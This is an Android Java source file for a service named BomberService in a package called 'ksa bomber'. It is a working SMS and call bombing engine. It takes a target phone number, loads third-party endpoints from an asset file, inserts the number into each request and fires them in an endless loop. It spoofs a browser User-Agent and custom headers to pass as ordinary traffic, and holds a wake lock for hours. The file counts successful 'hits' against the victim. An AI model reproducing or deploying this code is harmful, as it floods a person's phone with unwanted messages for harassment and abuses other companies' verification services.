package com.ksa.bomber;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class BomberService extends Service {

    public static final String ACTION_START = "com.ksa.bomber.START";
    public static final String ACTION_STOP = "com.ksa.bomber.STOP";

    public static final String EXTRA_PHONE = "phone";
    public static final String EXTRA_CATEGORY = "category";
    public static final String EXTRA_DELAY = "delay";

    private static final String CHANNEL_ID = "bomber_engine";
    private static final int NOTIFICATION_ID = 101;

    private static volatile Callback callback;
    private static volatile boolean running = false;

    private volatile boolean stopRequested = false;

    private ExecutorService executor;
    private PowerManager.WakeLock wakeLock;

    private int sent = 0;
    private int hits = 0;
    private int misses = 0;

    public interface Callback {
        void onStats(int sent, int hit, int miss);

        void onHit(String name, boolean ok);

        void onFinished(int hit, int miss, int total);
    }

    public static void setCallback(Callback value) {
        callback = value;
    }

    public static void clearCallback(Callback value) {
        if (callback == value) {
            callback = null;
        }
    }

    public static boolean isRunning() {
        return running;
    }

    @Override
    public void onCreate() {
        super.onCreate();

        executor = Executors.newSingleThreadExecutor();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null) {
            return START_NOT_STICKY;
        }

        String action = intent.getAction();

        if (ACTION_STOP.equals(action)) {
            requestStop();
            return START_NOT_STICKY;
        }

        if (ACTION_START.equals(action) && !running) {
            String phone = intent.getStringExtra(EXTRA_PHONE);
            String category = intent.getStringExtra(EXTRA_CATEGORY);
            int delay = intent.getIntExtra(EXTRA_DELAY, 300);

            if (phone == null || category == null) {
                stopSelf();
                return START_NOT_STICKY;
            }

            sent = 0;
            hits = 0;
            misses = 0;
            stopRequested = false;
            running = true;

            startForeground(
                    NOTIFICATION_ID,
                    buildNotification("Engine starting…")
            );

            acquireWakeLock();

            executor.execute(() ->
                    runLoop(phone, category, delay)
            );
        }

        return START_NOT_STICKY;
    }

    private void runLoop(String phone, String category, int delay) {
        try {
            List<Endpoint> endpoints =
                    loadEndpoints(category);

            if (endpoints.isEmpty()) {
                return;
            }

            int index = 0;

            while (!stopRequested) {
                Endpoint endpoint =
                        endpoints.get(index % endpoints.size());

                index++;
                sent++;
                postStats();

                boolean success = fire(endpoint, phone);

                if (success) {
                    hits++;
                } else {
                    misses++;
                }

                postStats();
                postHit(endpoint.name, success);

                if (sent == 1 || sent % 10 == 0) {
                    updateNotification(
                            sent + " sent · "
                                    + hits + " hit · "
                                    + misses + " miss"
                    );
                }

                if (stopRequested) {
                    break;
                }

                try {
                    Thread.sleep(
                            Math.max(
                                    80,
                                    Math.min(delay, 1500)
                            )
                    );
                } catch (InterruptedException interrupted) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        } catch (Exception ignored) {
        } finally {
            finishEngine();
        }
    }

    private List<Endpoint> loadEndpoints(String category)
            throws Exception {

        JSONArray array =
                new JSONArray(readAsset("endpoints.json"));

        List<Endpoint> result = new ArrayList<>();

        for (int i = 0; i < array.length(); i++) {
            JSONObject object = array.getJSONObject(i);

            String endpointCategory =
                    object.optString("cat", "sms")
                            .toLowerCase(Locale.US);

            if (!category.equals("mix")
                    && !category.equals(endpointCategory)) {
                continue;
            }

            String url = object.optString("url", "");

            if (url.isEmpty()) {
                continue;
            }

            Endpoint endpoint = new Endpoint();

            endpoint.name = object.optString(
                    "name",
                    "Node " + (i + 1)
            );

            endpoint.url = url;

            endpoint.method = object.optString(
                    "method",
                    "GET"
            ).toUpperCase(Locale.US);

            endpoint.contentType =
                    object.optString("ctype", "");

            endpoint.body =
                    object.optString("body", "");

            endpoint.referer =
                    object.optString("referer", "");

            /*
             * Custom headers support:
             *
             * "headers": {
             *     "token": "value",
             *     "source": "2",
             *     "User-Agent": "value"
             * }
             */
            endpoint.headers =
                    object.optJSONObject("headers");

            result.add(endpoint);
        }

        return result;
    }

    private boolean fire(Endpoint endpoint, String phone) {
        HttpURLConnection connection = null;

        try {
            String finalUrl =
                    endpoint.url.replace("{phone}", phone);

            connection = (HttpURLConnection)
                    new URL(finalUrl).openConnection();

            connection.setRequestMethod(endpoint.method);
            connection.setConnectTimeout(8000);
            connection.setReadTimeout(10000);
            connection.setUseCaches(false);
            connection.setDoInput(true);
            connection.setInstanceFollowRedirects(true);

            connection.setRequestProperty(
                    "User-Agent",
                    "Mozilla/5.0 (Linux; Android 13) "
                            + "AppleWebKit/537.36 "
                            + "(KHTML, like Gecko) "
                            + "Chrome/120.0.0.0 "
                            + "Mobile Safari/537.36"
            );

            connection.setRequestProperty(
                    "Accept",
                    "application/json, text/plain, */*"
            );

            connection.setRequestProperty(
                    "Accept-Language",
                    "en-US,en;q=0.9"
            );

            if (!endpoint.referer.isEmpty()) {
                connection.setRequestProperty(
                        "Referer",
                        endpoint.referer
                );
            }

            /*
             * Apply endpoint-specific headers.
             * These override default headers with the same name.
             */
            if (endpoint.headers != null) {
                Iterator<String> keys =
                        endpoint.headers.keys();

                while (keys.hasNext()) {
                    String key = keys.next();
                    String value =
                            endpoint.headers.optString(key, "");

                    if (!key.isEmpty()) {
                        connection.setRequestProperty(key, value);
                    }
                }
            }

            boolean canHaveBody =
                    !endpoint.method.equals("GET")
                            && !endpoint.method.equals("HEAD")
                            && !endpoint.body.isEmpty();

            if (canHaveBody) {
                String body =
                        endpoint.body.replace("{phone}", phone);

                byte[] data =
                        body.getBytes(StandardCharsets.UTF_8);

                String contentType =
                        endpoint.contentType.isEmpty()
                                ? "application/json"
                                : endpoint.contentType;

                connection.setDoOutput(true);

                connection.setRequestProperty(
                        "Content-Type",
                        contentType
                );

                connection.setFixedLengthStreamingMode(
                        data.length
                );

                try (OutputStream output =
                             connection.getOutputStream()) {

                    output.write(data);
                    output.flush();
                }
            }

            int responseCode =
                    connection.getResponseCode();

            try {
                InputStream stream = responseCode >= 400
                        ? connection.getErrorStream()
                        : connection.getInputStream();

                if (stream != null) {
                    stream.close();
                }
            } catch (Exception ignored) {
            }

            return responseCode >= 200
                    && responseCode < 400;

        } catch (Exception e) {
            return false;
        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }

    private void postStats() {
        Callback current = callback;

        if (current != null) {
            current.onStats(sent, hits, misses);
        }
    }

    private void postHit(String name, boolean ok) {
        Callback current = callback;

        if (current != null) {
            current.onHit(name, ok);
        }
    }

    private void requestStop() {
        stopRequested = true;

        if (executor != null) {
            executor.shutdownNow();
        }

        if (!running) {
            stopForeground(true);
            stopSelf();
        }
    }

    private void finishEngine() {
        running = false;
        releaseWakeLock();

        Callback current = callback;

        if (current != null) {
            current.onFinished(hits, misses, sent);
        }

        stopForeground(true);
        stopSelf();
    }

    private String readAsset(String name) throws Exception {
        try (InputStream input = getAssets().open(name);
             ByteArrayOutputStream output =
                     new ByteArrayOutputStream()) {

            byte[] buffer = new byte[8192];
            int count;

            while ((count = input.read(buffer)) != -1) {
                output.write(buffer, 0, count);
            }

            return new String(
                    output.toByteArray(),
                    StandardCharsets.UTF_8
            );
        }
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel channel =
                    new NotificationChannel(
                            CHANNEL_ID,
                            "Bomber engine",
                            NotificationManager.IMPORTANCE_LOW
                    );

            NotificationManager manager =
                    getSystemService(
                            NotificationManager.class
                    );

            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    private Notification buildNotification(String text) {
        Intent openIntent =
                new Intent(this, MainActivity.class);

        PendingIntent pendingIntent =
                PendingIntent.getActivity(
                        this,
                        0,
                        openIntent,
                        PendingIntent.FLAG_UPDATE_CURRENT
                                | PendingIntent.FLAG_IMMUTABLE
                );

        Notification.Builder builder;

        if (Build.VERSION.SDK_INT >= 26) {
            builder = new Notification.Builder(
                    this,
                    CHANNEL_ID
            );
        } else {
            builder = new Notification.Builder(this);
        }

        return builder
                .setContentTitle("ksa BOMBER")
                .setContentText(text)
                .setSmallIcon(
                        android.R.drawable.stat_notify_sync
                )
                .setContentIntent(pendingIntent)
                .setOngoing(true)
                .setOnlyAlertOnce(true)
                .build();
    }

    private void updateNotification(String text) {
        try {
            NotificationManager manager =
                    (NotificationManager)
                            getSystemService(
                                    NOTIFICATION_SERVICE
                            );

            if (manager != null) {
                manager.notify(
                        NOTIFICATION_ID,
                        buildNotification(text)
                );
            }
        } catch (Exception ignored) {
        }
    }

    private void acquireWakeLock() {
        try {
            PowerManager manager =
                    (PowerManager)
                            getSystemService(POWER_SERVICE);

            if (manager != null) {
                wakeLock = manager.newWakeLock(
                        PowerManager.PARTIAL_WAKE_LOCK,
                        "ksa:BomberEngine"
                );

                wakeLock.setReferenceCounted(false);
                wakeLock.acquire(
                        6 * 60 * 60 * 1000L
                );
            }
        } catch (Exception ignored) {
        }
    }

    private void releaseWakeLock() {
        try {
            if (wakeLock != null && wakeLock.isHeld()) {
                wakeLock.release();
            }
        } catch (Exception ignored) {
        }

        wakeLock = null;
    }

    @Override
    public void onDestroy() {
        stopRequested = true;

        if (executor != null) {
            executor.shutdownNow();
        }

        releaseWakeLock();
        running = false;

        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private static class Endpoint {
        String name;
        String url;
        String method;
        String contentType;
        String body;
        String referer;
        JSONObject headers;
    }
}
